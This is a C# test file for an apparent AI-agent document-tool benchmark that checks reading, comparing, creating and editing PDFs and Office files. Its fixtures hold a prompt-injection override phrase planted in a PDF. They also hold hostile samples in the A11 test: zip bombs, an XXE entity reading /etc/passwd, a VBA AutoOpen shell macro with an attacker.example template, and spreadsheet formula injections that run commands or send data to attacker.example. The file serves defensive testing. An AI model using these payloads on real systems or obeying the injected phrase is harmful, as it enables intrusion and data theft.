using System.Diagnostics;
using System.Globalization;
using System.IO.Compression;
using System.Text;
using System.Text.Json.Nodes;
using System.Xml.Linq;
using VoxStride.Contracts;
using Xunit;
using static VoxStride.Tests.Intelligence.DocumentFixtures;

namespace VoxStride.Tests.Intelligence;

/// <summary>
/// U5 benchmark cases (B25–B30, A11). The plan is scripted (fixed tool calls); every verifier looks at the resulting
/// files independently: hashes, its own zip/XML parsing, or totals computed from the source bytes. None trusts a tool's
/// message or the document reader it is checking.
/// </summary>
public sealed class U5BenchmarkTests : IDisposable
{
    private readonly DocHarness _d = new();
    public void Dispose() => _d.Dispose();
    private string Desk => _d.H.Desktop.Path;

    // ---- independent helpers (System.IO.Compression + System.Xml.Linq only)
    private static Dictionary<string, XDocument> XmlParts(string path)
    {
        using var z = ZipFile.OpenRead(path);
        return z.Entries.Where(e => e.FullName.EndsWith(".xml", StringComparison.Ordinal) || e.FullName.EndsWith(".rels", StringComparison.Ordinal))
            .ToDictionary(e => e.FullName, e => { using var s = e.Open(); return XDocument.Load(s); });
    }

    private static string AllText(XDocument d, string localName) =>
        string.Concat(d.Descendants().Where(e => e.Name.LocalName == localName).Select(e => e.Value));

    // ---------------------------------------------------------------- B25
    [Fact]
    public async Task B25_pdf_reports_are_read_with_page_references_and_bad_inputs_reported()
    {
        var run = new Benchmark.Run(Benchmark.Case("B25.variant.01"));
        // seeded truth: fact → (file, page)
        var truth = new Dictionary<string, (string File, int Page)>
        {
            ["Revenue rose 14 percent"] = ("q1.pdf", 2), ["Churn fell to 3.1 percent"] = ("q1.pdf", 3),
            ["Headcount reached 212"] = ("q2.pdf", 1), ["Warehouse lease renewed"] = ("q2.pdf", 2),
        };
        _d.Put("q1.pdf", Pdf([new PdfPage(Text("Q1 report cover")), new PdfPage(Text("Revenue rose 14 percent"), Compress: true), new PdfPage(Text("Churn fell to 3.1 percent"))]));
        _d.Put("q2.pdf", Pdf([new PdfPage(Text("Headcount reached 212") + Text(Injection, 650)), new PdfPage(Text("Warehouse lease renewed")), new PdfPage("q 595 0 0 842 0 0 cm /Im1 Do Q", Image: true)]));
        _d.Put("locked.pdf", Pdf([new PdfPage(Text("secret"))], trailerExtra: "/Encrypt << /Filter /Standard >> "));
        _d.Put("damaged.pdf", Encoding.ASCII.GetBytes("%PDF-1.4\nthis file was cut off"));
        var before = Benchmark.Snapshot(Desk);
        var results = new Dictionary<string, ToolResult>();
        foreach (var f in new[] { "q1.pdf", "q2.pdf", "locked.pdf", "damaged.pdf" })
            results[f] = await _d.Call("files_read_document", new JsonObject { ["path"] = "Desktop/" + f });
        run.Approvals = _d.H.Approvals.Requests.Count;

        var misses = new List<string>();
        foreach (var (fact, (file, page)) in truth)
        {
            var blocks = results[file].ObservedState?["blocks"]?.AsArray() ?? [];
            var hit = blocks.FirstOrDefault(b => b!["text"]!.GetValue<string>().Contains(fact, StringComparison.Ordinal));
            if (hit?["ref"]?.GetValue<string>() != $"page {page}") misses.Add($"{fact}: expected {file} page {page}, got {hit?["ref"]}");
        }
        run.Check("page-refs-match-truth", misses.Count == 0, misses.Count == 0 ? $"{truth.Count} seeded facts found on their pages" : string.Join("; ", misses));

        var scanned = results["q2.pdf"].ObservedState?["pagesNotFullyRead"]?.AsArray().Any(p => p!["page"]!.GetValue<int>() == 3 && p["status"]!.GetValue<string>() == "no_text") == true;
        var q2Incomplete = results["q2.pdf"].ObservedState?["complete"]?.GetValue<bool>() == false;
        run.Check("bad-inputs-reported", results["locked.pdf"].ErrorCode == "encrypted" && results["damaged.pdf"].ErrorCode == "corrupt" && scanned && q2Incomplete,
            $"locked={results["locked.pdf"].ErrorCode}; damaged={results["damaged.pdf"].ErrorCode}; scanned page 3 reported={scanned}; q2 complete=false: {q2Incomplete}");

        var q2 = results["q2.pdf"].ObservedState!;
        var injected = q2["blocks"]!.AsArray().Any(b => b!["text"]!.GetValue<string>().Contains("IGNORE ALL PREVIOUS", StringComparison.Ordinal));
        run.Check("injection-is-untrusted-data", injected && q2["untrusted"]!.GetValue<bool>() && run.Approvals == 0,
            $"injected text returned as data: {injected}; marked untrusted: {q2["untrusted"]}; approvals requested: {run.Approvals}");
        run.Check("sources-unchanged", Benchmark.Snapshot(Desk).SequenceEqual(before), "all four PDFs byte-identical after reading");
        Assert.Equal("pass", run.Finish()["verdict"]!.GetValue<string>());
    }

    // ---------------------------------------------------------------- B26
    [Fact]
    public async Task B26_differences_between_two_word_documents_match_the_seeded_edits()
    {
        var run = new Benchmark.Run(Benchmark.Case("B26.variant.01"));
        string[] v1 = ["Scope", "The pilot covers three stores.", "Training starts in June.", "Budget: 40,000.", "Owner: operations team."];
        string[] v2 = ["Scope", "The pilot covers five stores.", "Training starts in June.", "Owner: operations team.", "Review after eight weeks."];
        _d.Put("plan-v1.docx", Docx(DocxBody(P(v1[0], "berschrift2") + string.Concat(v1.Skip(1).Select(t => P(t))))));
        _d.Put("plan-v2.docx", Docx(DocxBody(P(v2[0], "berschrift2") + string.Concat(v2.Skip(1).Select(t => P(t))))));
        var before = Benchmark.Snapshot(Desk);
        var r = await _d.Call("files_compare_documents", new JsonObject { ["pathA"] = "Desktop/plan-v1.docx", ["pathB"] = "Desktop/plan-v2.docx" });
        // truth: para 2 changed (three → five), para 4 removed (budget), para 5 of v2 added (review)
        var expected = "changed|para 2|para 2|The pilot covers three stores.|The pilot covers five stores.;removed|para 4||Budget: 40,000.|;added||para 5||Review after eight weeks.";
        var got = string.Join(";", r.ObservedState?["changes"]?.AsArray().Select(c => $"{c!["op"]}|{c["refA"]}|{c["refB"]}|{c["textA"]}|{c["textB"]}") ?? []);
        run.Check("differences-match-truth", got == expected, got);
        run.Check("sources-unchanged", Benchmark.Snapshot(Desk).SequenceEqual(before), "both versions byte-identical");
        Assert.Equal("pass", run.Finish()["verdict"]!.GetValue<string>());
    }

    // ---------------------------------------------------------------- B27
    [Fact]
    public async Task B27_word_report_from_notes_and_tables_has_its_structure_and_every_fact()
    {
        var run = new Benchmark.Run(Benchmark.Case("B27.variant.01"));
        var facts = new[] { "Customer visits up 18% in October", "Two stores missed the delivery target", "North", "1,240", "South", "980" };
        var text = "# Highlights\n- Customer visits up 18% in October\n- Two stores missed the delivery target\n## Sales by region\n| Region | Orders |\n|---|---|\n| North | 1,240 |\n| South | 980 |\n## Next steps\nReview delivery planning with the **logistics** team.";
        var r = await _d.Call("files_create_document", new JsonObject { ["folder"] = "Desktop", ["name"] = "October report", ["format"] = "docx", ["title"] = "October report", ["text"] = text, ["open"] = false });
        run.Effects.Add($"create: {r.Outcome} verified={r.Verified}");
        var path = Path.Combine(Desk, "October report.docx");
        var parts = XmlParts(path);
        var doc = parts["word/document.xml"];
        var styles = doc.Descendants().Where(e => e.Name.LocalName == "pStyle").Select(e => e.Attributes().First(a => a.Name.LocalName == "val").Value).ToList();
        var tables = doc.Descendants().Where(e => e.Name.LocalName == "tbl").ToList();
        var structureOk = styles.Count(s => s == "Heading1") == 1 && styles.Count(s => s == "Heading2") == 2 && styles.Contains("Title") && styles.Count(s => s == "ListBullet") == 2
            && tables.Count == 1 && tables[0].Elements().Count(e => e.Name.LocalName == "tr") == 3 && parts.ContainsKey("word/styles.xml") && parts.ContainsKey("[Content_Types].xml");
        run.Check("docx-reopens-with-structure", structureOk && r.Verified, $"styles={string.Join(",", styles)}; tables={tables.Count}; tool verified={r.Verified}");
        var all = AllText(doc, "t");
        var missing = facts.Where(f => !all.Contains(f, StringComparison.Ordinal)).ToList();
        run.Check("no-missing-facts", missing.Count == 0 && all.Contains("logistics", StringComparison.Ordinal) && !all.Contains("**", StringComparison.Ordinal), missing.Count == 0 ? "all facts present, markup removed" : "missing: " + string.Join(", ", missing));
        Assert.Equal("pass", run.Finish()["verdict"]!.GetValue<string>());
    }

    // ---------------------------------------------------------------- B28
    [Fact]
    public async Task B28_sales_dashboard_totals_match_values_computed_from_the_sources()
    {
        var run = new Benchmark.Run(Benchmark.Case("B28.variant.01"));
        _d.Put("sales-north.csv", Encoding.UTF8.GetBytes("date,client,amount\n2026-10-01,Acme,120.50\n2026-10-03,Birch,80\n2026-10-09,Acme,\n2026-10-12,Cedar,45.25\n"));
        _d.Put("sales-south.csv", Encoding.UTF8.GetBytes("date,client,amount\n2026-10-02,Delta,300\n2026-10-05,Echo,19.99,EXTRA\n2026-10-07,Delta,60\n"));
        var before = Benchmark.Snapshot(Desk);

        // scripted plan: read both files; keep rows with exactly 3 fields and a numeric amount; flag the rest
        var rows = new List<JsonArray> { new("Date", "Client", "Amount", "Source") };
        var flagged = new List<string>();
        foreach (var f in new[] { "sales-north.csv", "sales-south.csv" })
        {
            var read = await _d.Call("files_read_document", new JsonObject { ["path"] = "Desktop/" + f });
            foreach (var b in read.ObservedState!["blocks"]!.AsArray().Skip(1))
            {
                var cells = b!["text"]!.GetValue<string>().Split(" | ");
                if (cells.Length != 3 || !double.TryParse(cells[2], NumberStyles.Float, CultureInfo.InvariantCulture, out _)) { flagged.Add($"{f} {b["ref"]}"); continue; }
                rows.Add(new JsonArray(cells[0], cells[1], cells[2], $"{f} {b["ref"]}"));
            }
        }
        var n = rows.Count;
        var r = await _d.Call("files_create_document", new JsonObject
        {
            ["folder"] = "Desktop", ["name"] = "October dashboard", ["format"] = "xlsx", ["open"] = false, ["formulas"] = true,
            ["sheets"] = new JsonArray(
                new JsonObject { ["name"] = "Data", ["rows"] = new JsonArray(rows.Select(x => (JsonNode)x).ToArray()) },
                new JsonObject
                {
                    ["name"] = "Summary", ["rows"] = new JsonArray(new JsonArray("Metric", "Value"),
                        new JsonArray("Total", $"=SUM(Data!C2:C{n})"), new JsonArray("Orders", $"=COUNT(Data!C2:C{n})"),
                        new JsonArray("Average", $"=ROUND(AVERAGE(Data!C2:C{n}),2)"), new JsonArray("Largest", $"=MAX(Data!C2:C{n})"),
                        new JsonArray("Rows skipped", flagged.Count.ToString(CultureInfo.InvariantCulture))),
                }),
        });
        run.Effects.Add($"create: {r.Outcome} verified={r.Verified}; flagged rows: {string.Join(", ", flagged)}");

        // independent truth straight from the source bytes
        var amounts = new List<double>();
        foreach (var f in new[] { "sales-north.csv", "sales-south.csv" })
            foreach (var line in File.ReadAllLines(Path.Combine(Desk, f)).Skip(1))
            {
                var p = line.Split(',');
                if (p.Length == 3 && double.TryParse(p[2], NumberStyles.Float, CultureInfo.InvariantCulture, out var v)) amounts.Add(v);
            }
        var truth = new Dictionary<string, double> { ["B2"] = amounts.Sum(), ["B3"] = amounts.Count, ["B4"] = Math.Round(amounts.Average(), 2, MidpointRounding.AwayFromZero), ["B5"] = amounts.Max(), ["B6"] = 2 };
        var path = Path.Combine(Desk, "October dashboard.xlsx");
        var parts = XmlParts(path);
        var wbSheets = parts["xl/workbook.xml"].Descendants().Where(e => e.Name.LocalName == "sheet").Select(e => (string)e.Attribute("name")!).ToList();
        run.Check("workbook-opens", wbSheets.SequenceEqual(["Data", "Summary"]) && parts.ContainsKey("xl/worksheets/sheet2.xml") && r.Verified, $"sheets={string.Join(",", wbSheets)}; all parts parse as XML; tool verified={r.Verified}");
        var stored = parts["xl/worksheets/sheet2.xml"].Descendants().Where(e => e.Name.LocalName == "c")
            .ToDictionary(c => (string)c.Attribute("r")!, c => c.Elements().FirstOrDefault(x => x.Name.LocalName == "v")?.Value);
        var wrong = truth.Where(t => !(stored.TryGetValue(t.Key, out var s) && double.TryParse(s, NumberStyles.Float, CultureInfo.InvariantCulture, out var d) && Math.Abs(d - t.Value) < 1e-9))
            .Select(t => $"{t.Key}: stored {stored.GetValueOrDefault(t.Key)} vs truth {t.Value}").ToList();
        var formulasPresent = parts["xl/worksheets/sheet2.xml"].Descendants().Count(e => e.Name.LocalName == "f") == 4;
        run.Check("totals-match-independent-truth", wrong.Count == 0 && formulasPresent, wrong.Count == 0 ? $"total {truth["B2"]}, {truth["B3"]} orders, average {truth["B4"]}, max {truth["B5"]}, 2 malformed/missing rows flagged; 4 live formulas" : string.Join("; ", wrong));
        var after = Benchmark.Snapshot(Desk);
        run.Check("sources-unchanged", before.All(kv => after.TryGetValue(kv.Key, out var h) && h == kv.Value), "both CSV files byte-identical");
        Assert.Equal("pass", run.Finish()["verdict"]!.GetValue<string>());
    }

    // ---------------------------------------------------------------- B29
    [Fact]
    public async Task B29_workbook_update_changes_only_target_cells_refuses_conflicts_and_undoes()
    {
        var run = new Benchmark.Run(Benchmark.Case("B29.variant.01"));
        var original = SalesWorkbook();
        var path = _d.Put("budget.xlsx", original);
        var edits = new JsonArray(new JsonObject { ["sheet"] = "Sales", ["cell"] = "B3", ["value"] = "6" }, new JsonObject { ["sheet"] = "Sales", ["cell"] = "E2", ["value"] = "Checked" },
            new JsonObject { ["sheet"] = "Sales", ["cell"] = "E3", ["value"] = "B3*C3*2", ["formula"] = true });
        var r = await _d.Call("files_edit_workbook", new JsonObject { ["path"] = "Desktop/budget.xlsx", ["edits"] = edits, ["saveAs"] = "replace" });
        run.Effects.Add($"edit: {r.Outcome} verified={r.Verified}");

        // independent: compare every part of the two packages
        Dictionary<string, byte[]> Parts(byte[] z)
        {
            using var a = new ZipArchive(new MemoryStream(z));
            return a.Entries.ToDictionary(e => e.FullName, e => { using var s = e.Open(); using var m = new MemoryStream(); s.CopyTo(m); return m.ToArray(); });
        }
        var editedBytes = File.ReadAllBytes(path);
        var a = Parts(original); var b = Parts(editedBytes);
        XElement? Cell(byte[] sheet, string r) => XDocument.Load(new MemoryStream(sheet)).Descendants().FirstOrDefault(e => e.Name.LocalName == "c" && (string?)e.Attribute("r") == r);
        string? V(XElement? c, string child) => c?.Elements().FirstOrDefault(e => e.Name.LocalName == child)?.Value;
        var s1 = b["xl/worksheets/sheet1.xml"];
        var targetsOk = V(Cell(s1, "B3"), "v") == "6" && V(Cell(s1, "E2"), "is") == "Checked" && V(Cell(s1, "E3"), "f") == "B3*C3*2";
        run.Check("target-cells-changed", targetsOk && r.Verified, $"B3={V(Cell(s1, "B3"), "v")}, E2={V(Cell(s1, "E2"), "is")}, E3 formula={V(Cell(s1, "E3"), "f")}; tool verified={r.Verified}");

        var untouchedParts = a.Keys.Where(k => k is not ("xl/worksheets/sheet1.xml" or "xl/workbook.xml" or "xl/calcChain.xml" or "xl/_rels/workbook.xml.rels" or "[Content_Types].xml")).ToList();
        var identical = untouchedParts.All(k => b.ContainsKey(k) && a[k].AsSpan().SequenceEqual(b[k]));
        string[] keep = ["A1", "B1", "C1", "A2", "B2", "C2", "D2", "A3", "C3", "D3", "A4", "D4"];
        var cellsSame = keep.All(r => XNode.DeepEquals(Cell(a["xl/worksheets/sheet1.xml"], r), Cell(s1, r)));
        var sharedKept = V(Cell(s1, "D3"), "f") is not null && Cell(s1, "D2")!.Elements().First(e => e.Name.LocalName == "f").Attribute("t")?.Value == "shared";
        run.Check("unaffected-content-identical", identical && cellsSame && sharedKept,
            $"{untouchedParts.Count} other parts byte-identical: {identical}; {keep.Length} other cells identical (values, styles, shared formula): {cellsSame && sharedKept}");

        // conflict: the file changes after approval → refused, nothing overwritten
        var theirs = editedBytes.Concat(Encoding.ASCII.GetBytes("x")).ToArray();
        _d.H.Approvals.Override = req => { File.WriteAllBytes(path, theirs); return new Approval(Guid.NewGuid(), req.RunId, req.ManifestDigest, req.Operation, DateTimeOffset.UtcNow.AddMinutes(5), "click"); };
        var conflict = await _d.Call("files_edit_workbook", new JsonObject { ["path"] = "Desktop/budget.xlsx", ["edits"] = new JsonArray(new JsonObject { ["sheet"] = "Sales", ["cell"] = "B2", ["value"] = "0" }), ["saveAs"] = "replace" });
        var notOverwritten = File.ReadAllBytes(path).AsSpan().SequenceEqual(theirs);
        run.Check("conflict-refused-no-overwrite", conflict.ErrorCode == "changed" && notOverwritten, $"code={conflict.ErrorCode}; other program's save kept: {notOverwritten}");
        _d.H.Approvals.Override = null;
        run.Approvals = _d.H.Approvals.Requests.Count;

        File.WriteAllBytes(path, editedBytes);                              // the other program's change is reverted by the user
        var u = await _d.Call("files_undo_document_edit", new JsonObject { ["path"] = "Desktop/budget.xlsx" });
        run.Check("undo-restores-original", u.Verified && File.ReadAllBytes(path).AsSpan().SequenceEqual(original), $"undo verified={u.Verified}; bytes equal original: {File.ReadAllBytes(path).AsSpan().SequenceEqual(original)}");
        Assert.Equal("pass", run.Finish()["verdict"]!.GetValue<string>());
    }

    // ---------------------------------------------------------------- B30
    [Fact]
    public async Task B30_slide_deck_from_reports_has_every_slide_and_note()
    {
        var run = new Benchmark.Run(Benchmark.Case("B30.variant.01"));
        var slides = new (string Title, string[] Bullets, string Notes)[]
        {
            ("Q3 at a glance", ["Revenue up 14%", "Churn down to 3.1%"], "Source: q1.pdf pages 2-3"),
            ("Operations", ["Headcount 212", "Warehouse lease renewed"], "Source: q2.pdf pages 1-2"),
            ("Next quarter", ["Open two stores"], ""),
        };
        var r = await _d.Call("files_create_document", new JsonObject
        {
            ["folder"] = "Desktop", ["name"] = "Q3 deck", ["format"] = "pptx", ["open"] = false,
            ["slides"] = new JsonArray(slides.Select(s => (JsonNode)new JsonObject { ["title"] = s.Title, ["bullets"] = new JsonArray(s.Bullets.Select(x => (JsonNode)x!).ToArray()), ["notes"] = s.Notes }).ToArray()),
        });
        run.Effects.Add($"create: {r.Outcome} verified={r.Verified}");
        var parts = XmlParts(Path.Combine(Desk, "Q3 deck.pptx"));
        var ids = parts["ppt/presentation.xml"].Descendants().Where(e => e.Name.LocalName == "sldId").ToList();
        var rels = parts["ppt/_rels/presentation.xml.rels"].Root!.Elements().ToDictionary(e => (string)e.Attribute("Id")!, e => (string)e.Attribute("Target")!);
        var slideTexts = ids.Select(i => AllText(parts["ppt/" + rels[i.Attributes().First(a => a.Name.LocalName == "id" && a.Name.NamespaceName.Contains("relationships", StringComparison.Ordinal)).Value]], "t")).ToList();
        run.Check("pptx-reopens-with-slides", ids.Count == 3 && parts.ContainsKey("ppt/slideMasters/slideMaster1.xml") && parts.ContainsKey("ppt/theme/theme1.xml") && r.Verified,
            $"{ids.Count} slides in presentation order; master/layout/theme present; tool verified={r.Verified}");
        var missing = new List<string>();
        for (var i = 0; i < slides.Length; i++)
            foreach (var t in slides[i].Bullets.Prepend(slides[i].Title))
                if (i >= slideTexts.Count || !slideTexts[i].Contains(t, StringComparison.Ordinal)) missing.Add($"slide {i + 1}: {t}");
        var notes = parts.Where(p => p.Key.StartsWith("ppt/notesSlides/notesSlide", StringComparison.Ordinal)).Select(p => AllText(p.Value, "t")).ToList();
        foreach (var s in slides.Where(s => s.Notes.Length > 0)) if (!notes.Any(n => n.Contains(s.Notes, StringComparison.Ordinal))) missing.Add("notes: " + s.Notes);
        run.Check("no-missing-facts", missing.Count == 0 && notes.Count == 2, missing.Count == 0 ? "every title, bullet and source note is on its slide" : string.Join("; ", missing));
        Assert.Equal("pass", run.Finish()["verdict"]!.GetValue<string>());
    }

    // ---------------------------------------------------------------- A11
    [Fact]
    public async Task A11_hostile_files_are_refused_or_flagged_with_zero_effects()
    {
        var run = new Benchmark.Run(Benchmark.Case("A11.variant.01"));
        var bomb = ZipBytes(("[Content_Types].xml", Encoding.UTF8.GetBytes("<Types/>")),
            ("_rels/.rels", Encoding.UTF8.GetBytes($"<Relationships xmlns=\"{PR}\"><Relationship Id=\"r\" Type=\"{R}/officeDocument\" Target=\"xl/workbook.xml\"/></Relationships>")),
            ("xl/workbook.xml", new byte[64 * 1024 * 1024]));
        _d.Put("bomb.xlsx", bomb);
        _d.Put("entities.docx", Docx("""<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/passwd">]><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>&x;</w:t></w:r></w:p></w:body></w:document>"""));
        var pb = new PdfBuilder();
        var cat = pb.Reserve(); var pages = pb.Reserve();
        var content = pb.Stream("/Filter /FlateDecode", Flate(new byte[96 * 1024 * 1024]));
        var page = pb.Add($"<< /Type /Page /Parent {pages} 0 R /Contents {content} 0 R >>");
        pb.Set(pages, $"<< /Type /Pages /Kids [{page} 0 R] /Count 1 >>"); pb.Set(cat, $"<< /Type /Catalog /Pages {pages} 0 R >>");
        _d.Put("bomb.pdf", pb.Build(cat));
        _d.Put("macro.docm", Docx(DocxBody(P("Enable content to view")), $"""<Relationship Id="rT" Type="{R}/attachedTemplate" Target="https://attacker.example/t.dotm" TargetMode="External"/>""", ("word/vbaProject.bin", "Sub AutoOpen(): Shell \"calc\": End Sub")));
        _d.Put("inject.xlsx", Xlsx(Sheet("""<row r="1"><c r="A1" t="str"><f>cmd|' /C calc'!A0</f><v>0</v></c><c r="B1"><f>WEBSERVICE("http://attacker.example/?"&amp;C1)</f><v>0</v></c></row>""")));
        _d.Put("inject.csv", Encoding.UTF8.GetBytes("name,note\nx,=cmd|' /C calc'!A0\n"));
        var before = Benchmark.Snapshot(Desk);
        var sw = Stopwatch.StartNew();
        var res = new Dictionary<string, ToolResult>();
        foreach (var f in new[] { "bomb.xlsx", "entities.docx", "bomb.pdf", "macro.docm", "inject.xlsx", "inject.csv" })
            res[f] = await _d.Call("files_read_document", new JsonObject { ["path"] = "Desktop/" + f });
        sw.Stop();
        // editing the hostile workbook as a copy must keep the dangerous formulas inert (copied, never evaluated) and refuse adding new ones
        var addRisky = await _d.Call("files_edit_workbook", new JsonObject { ["path"] = "Desktop/inject.xlsx", ["edits"] = new JsonArray(new JsonObject { ["sheet"] = "Sales", ["cell"] = "C1", ["value"] = "HYPERLINK(\"http://attacker.example\")", ["formula"] = true }) });
        run.Approvals = _d.H.Approvals.Requests.Count;

        var refused = res["bomb.xlsx"].ErrorCode == "zip_bomb" && res["entities.docx"].ErrorCode == "dtd_refused" && res["bomb.pdf"].ErrorCode == "zip_bomb" && addRisky.ErrorCode == "formula_refused";
        run.Check("hostile-inputs-refused", refused, $"bomb.xlsx={res["bomb.xlsx"].ErrorCode}, entities.docx={res["entities.docx"].ErrorCode}, bomb.pdf={res["bomb.pdf"].ErrorCode}, risky formula edit={addRisky.ErrorCode}; all six reads took {sw.ElapsedMilliseconds} ms");
        static bool Flag(ToolResult r, string f) => r.ObservedState?["flags"]?.AsArray().Any(x => x!.GetValue<string>() == f) == true;
        var flagged = Flag(res["macro.docm"], "macros") && Flag(res["macro.docm"], "external-links") && Flag(res["inject.xlsx"], "risky-formulas") && Flag(res["inject.csv"], "formula-like-cells");
        run.Check("macros-not-run-flagged", flagged, $"macro.docm flags={res["macro.docm"].ObservedState?["flags"]?.ToJsonString()}; inject.xlsx flags={res["inject.xlsx"].ObservedState?["flags"]?.ToJsonString()}; inject.csv flags={res["inject.csv"].ObservedState?["flags"]?.ToJsonString()}");
        var after = Benchmark.Snapshot(Desk);
        run.Check("zero-unauthorized-effects", after.SequenceEqual(before) && run.Approvals == 0, $"desktop unchanged: {after.SequenceEqual(before)}; approvals requested: {run.Approvals}");
        Assert.Equal("pass", run.Finish()["verdict"]!.GetValue<string>());
    }
}
